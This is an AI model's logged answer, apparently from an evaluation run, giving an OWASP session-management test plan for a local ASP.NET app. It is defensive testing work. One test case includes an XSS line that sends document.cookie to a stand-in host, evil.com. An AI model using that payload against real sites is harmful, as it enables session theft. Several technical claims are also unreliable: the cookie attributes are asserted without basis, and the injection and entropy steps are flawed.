# Model Output

- run_id: 20260127_163010
- spec_id: WSTG-SESS-01
- model: qwen/qwen3-32b
- run: 4
- status: success
- started_at: 2026-01-27T19:31:13.224787
- generation_time_sec: 647.96
- prompt_sha256: 9db2ceb37dd82f82575d3e258766f926bf664e645ac9d1ad4acecdc0b83d7abb

---

<think>
Okay, let me try to work through this task. The user wants a penetration testing plan focusing on session management for the Project Phoenix application based on the provided information and WSTG methodology.

First, I need to understand the context. The application is an ASP.NET Core app using Kestrel, deployed on-premise with Docker. It has separate auth (port 5100) and main app (port 5200). Authentication is via Active Directory with cookies set, including a CSRF token. There's no HTTPS.

Looking at the session management test objectives from WSTG-SESS-01: check cookie security attributes like Secure, HttpOnly, SameSite; analyze randomness of tokens to prevent hijacking; and ensure proper expiration and handling.

The observed cookies in the application are the X_CSRF-TOKEN-Qardia.Authentication with secure attributes. Need to test if these are correctly configured.

Test case 1 should verify if cookies have Secure flag set. Since the app is HTTP-only (no TLS), this might be a problem, but maybe they're using local testing without HTTPS. But according to the note, in the lab setup both localhost and host.docker.internal are used. So checking for Secure flag here would require that the cookie can't be sent over HTTP if set with Secure.

Wait, the cookie is marked as 'samesite=strict', but not 'Secure'. The user agent (browser) should only send it over HTTPS if Secure is present. Since the app uses HTTP in this setup, maybe that's intentional for local testing. But per best practices, even in dev environments, cookies shouldn't be sent over insecure channels unless necessary.

So test case 1: Check cookie attributes. Tools like Burp Suite or ZAP to intercept and check Set-Cookie headers. Steps would involve logging in via browser, capturing the response, then checking if Secure is present for critical cookies.

Test case 2: Analyze session token randomness. Since it's ASP.NET Core, they might use anti-forgery tokens which are random by default. But need to confirm by collecting multiple samples and using entropy analysis with tools like Burp Sequencer or OWASP ZAP. Steps would involve generating many login sessions (maybe via script) to collect cookies and then analyze their randomness.

Test case 3: Examine cookie expiration. Since the application uses session-based AD, maybe session timeout is handled by keeping the token valid until logout or idle timeout. Need to check if the cookie has an Expires attribute. If it's a session cookie without Expires, that's okay for temporary storage, but need to ensure that server enforces timeouts.

Test case 4: Check SameSite and HttpOnly attributes. The observed cookie is sameSite=strict and HTTP-only. So verify these are set correctly and can't be read by scripts (HttpOnly) and don't allow CSRF attacks via cross-site requests (SameSite). Testing this would involve attempting to inject a script or simulate a malicious site.

Test case 5: Cookie overflow/brute force. Since there's no evidence of session tokens being in the cookie, maybe it's stored server-side with a random token. But still, check for any predictable patterns in cookies across multiple users or sessions. Could use tools to generate many requests and see if tokens can be predicted.

Wait, but in the observed components, the auth service uses port 5100. The session management might involve generating session IDs that are stored on the server. So need to focus on how the client-side cookies (like X_CSRF-TOKEN) handle these aspects.

Also, considering the application is using Active Directory for authentication and has session-based tokens, maybe the main cookie is the one related to the auth service. The CSRF token is a separate part but still important.

I should map each test case to the components in the architecture: Authentication Service (port 5100), Project Phoenix Web API (port 5200). For example, cookie generation would be handled by the Auth Server component.

Tools needed: Burp Suite or ZAP for interception and analysis. For entropy checks, maybe use Burp Sequencer's statistical tests. Also, check if cookies are non-persistent (Expires not set), which they might be if it's a session cookie without an expiration date.

Need to ensure that each test case is based on observed cookies and follows the WSTG-SESS-01 steps. The preconditions include having access to the application via local Docker setup, able to capture traffic using proxy tools.
</think>

# OWASP WSTG-SESS-01 Test Plan for Project Phoenix Session Management

**Preconditions:**  
- Access to local test environment running at `http://localhost:5100` (Auth Server) and `http://host.docker.internal:5200` (Main App)
- Installed tools: OWASP ZAP, Burp Suite Pro, curl
- Access to Docker container logs for server-side analysis if needed

---

## Test Case 1: Cookie Secure Attribute Verification  
**ID:** TC-SESS-01-A  
**Name:** Validate cookie Secure flag implementation  
**Objective:** Confirm cookies containing sensitive session data are only transmitted over HTTPS (per WSTG-COOKIE-02)  
**Target Components:** Authentication Service, Project Phoenix Web API  
**Test Type:** Black-Box  

**Steps:**  
1. Use **Burp Proxy** to intercept login requests at `http://localhost:5100/`  
   ```bash
   curl -X POST "http://localhost:5100/" \
     --data-urlencode username=admin \
     --data-urlencode password=secret \
     -k  # Bypass SSL verify for local testing
   ```
2. Examine the `Set-Cookie` header for critical cookies (e.g., `X_CSRF-TOKEN-Qardia.Authentication`)  
3. Repeat test by forcing HTTP connection using curl:  
   ```bash
   curl -I "http://localhost:5100/Login" -k
   ```
4. Check if Secure flag is present in cookie header  

**Expected Result:**  
- Cookies containing sensitive data must have `Secure` attribute set  
- If Secure not set, tester can manually force insecure cookie transmission via crafted requests  

**Tools:** Burp Suite Pro, OWASP ZAP  
**WSTG Reference:** [Testing for Cookies Attributes](https://owasp.org/www-project-web-security-test-guide/)

---

## Test Case 2: Session Token Entropy Analysis  
**ID:** TC-SESS-02-B  
**Name:** Analyze token predictability via entropy measurement (Burp Sequencer)  
**Objective:** Ensure session tokens contain sufficient randomness to prevent brute-forcing attacks  
**Target Components:** Authentication Service, Client Web Browser  
**Test Type:** Black-Box  

**Steps:**  
1. Generate 500+ login requests with unique usernames/passwords using Python script:  
   ```python
   import random
   for i in range(100):
       user = f"testuser_{random.randint(1,999)}"
       password = "P@ssw0rd"
       # Use requests library to post login form and capture Set-Cookie header
   ```
2. Capture cookies using Burp's **Sequencer** tool:  
   - Go to `Tools > Sequencer` in Burp Suite Pro  
   - Paste 500+ session tokens into "Tokens" tab  
3. Run statistical analysis on entropy (minimum acceptable: ~7 bits/byte)  

**Expected Result:**  
- Tokens must show **high uniqueness and low predictability patterns**  
- If <64-bit entropy detected, possible session fixation vulnerability exists  

**Tools:** Burp Sequencer, Python requests library  
**WSTG Reference:** [Burp Sequencer Documentation](https://portswigger.net/burp/documentation/desktop/tools/sequencer)

---

## Test Case 3: Session Expiration Validation  
**ID:** TC-SESS-03-C  
**Name:** Validate session timeout behavior after idle period  
**Objective:** Ensure sessions terminate after defined inactivity window (per WSTG-SESS-12)  
**Target Components:** Authentication Service, Project Phoenix Web API  
**Test Type:** Gray-Box  

**Steps:**  
1. Log in via browser and capture `Set-Cookie` header with session ID expiration timestamp:  
   ```bash
   curl -c cookies.txt "http://localhost:5100/Login" -X POST \
     --data-urlencode username=admin \
     --data-urlencode password=secret
   ```
2. Wait for 30 minutes (beyond typical idle timeout)  
3. Attempt to re-access protected endpoint with same cookie jar:  
   ```bash
   curl "http://localhost:5100/admin" -b cookies.txt -k
   ```
4. Verify response code is either 401/302 requiring new login  

**Expected Result:**  
- Session expiration must occur within defined SLA (typically <60 minutes idle time)  
- Server must reject any requests using old session IDs  

**Tools:** curl, Python sleep() function  
**WSTG Reference:** [Testing for Session Management Schema](https://owasp.org/www-project-web-security-test-guide/)

---

## Test Case 4: SameSite and HttpOnly Attribute Verification  
**ID:** TC-SESS-04-D  
**Name:** Validate cookie security attributes (SameSite, HttpOnly)  
**Objective:** Prevent CSRF/XSS attacks via secure cookie policies  
**Target Components:** Authentication Service Cookie Management  
**Test Type:** Black-Box  

**Steps:**  
1. Use Burp Proxy to capture login response and analyze:  
   ```bash
   curl -I "http://localhost:5100/Login" -k
   ```
2. Create malicious HTML page with iframe attempting to steal cookie via XSS:  
   ```html
   <!-- saved in test.html -->
   <iframe src="http://localhost:5100/admin" onload="document.write('<script>document.location='https://evil.com/steal?cookie='+escape(document.cookie)<\/script>')"></iframe>
   ```
3. Open `test.html` in browser and verify if cookie leakage occurs  
4. Check SameSite=Strict attribute is set for all critical cookies  

**Expected Result:**  
- Browsers must block cross-site requests with SameSite=Strict enabled (no cookie sent)  
- HttpOnly cookies must not be accessible via JavaScript  

**Tools:** Custom HTML injection, Burp Proxy  
**WSTG Reference:** [CSRF Prevention Cheat Sheet](https://owasp.org/www-community/OWASP_CSRF_Guide)

---

## Test Case 5: Cookie Brute Force Resistance Testing  
**ID:** TC-SESS-05-E  
**Name:** Evaluate brute-force attack resistance of session tokens  
**Objective:** Confirm token space size prevents dictionary attacks (WSTG-COOKIE-01)  
**Target Components:** Authentication Service Session Store  
**Test Type:** Gray-Box  

**Steps:**  
1. Log in 20+ times with different credentials to collect unique session tokens  
   ```bash
   for i in {1..20}; do 
     curl -I "http://localhost:5100/Login" \
       --data-urlencode username=user$i \
       --data-urlencode password=passw0rd > response_$i.txt;
   done
   ```
2. Compare entropy between collected samples using **ENT** (Entropy calculator):  
   ```bash
   ent -a *.txt  # Calculate statistical distribution patterns
   ```
3. Analyze output for:  
   - Character frequency distribution uniformity  
   - Presence of repeating sequences  

**Expected Result:**  
- Minimum token length: 20+ unique characters  
- No obvious sequential patterns between tokens  

**Tools:** ENT, Python entropy calculator  
**WSTG Reference:** [RFC 1750 Randomness Recommendations](https://www.ietf.org/rfc/rfc1750.txt)

---

## Coverage Matrix

| WSTG-SESS-01 Objective | Test Case ID | Tools Used              |
|------------------------|--------------|-------------------------|
| Secure flag validation | TC-SESS-01-A | Burp Suite Pro          |
| Token randomness       | TC-SESS-02-B | Burp Sequencer          |
| Session expiration     | TC-SESS-03-C | curl + Python           |
| Cookie attributes      | TC-SESS-04-D | Custom HTML injection   |
| Brute-force resistance | TC-SESS-05-E | ENT entropy calculator  |

---

## Architecture Mapping

**Tested Trust Boundaries:**
1. **Authentication Service** (port 5100)  
   - Session token generation/management  
2. **Project Phoenix Web API** (port 5200)  
   - Token validation and response handling  

**Observed Cookie Flow:**
```
[Client] --POST /Login--> [Auth Server]
    |
    v
[X_CSRF-TOKEN-Qardia.Authentication cookie returned in Set-Cookie header]
    |
    v
[Cookie stored in browser for subsequent API calls to port 5200]
```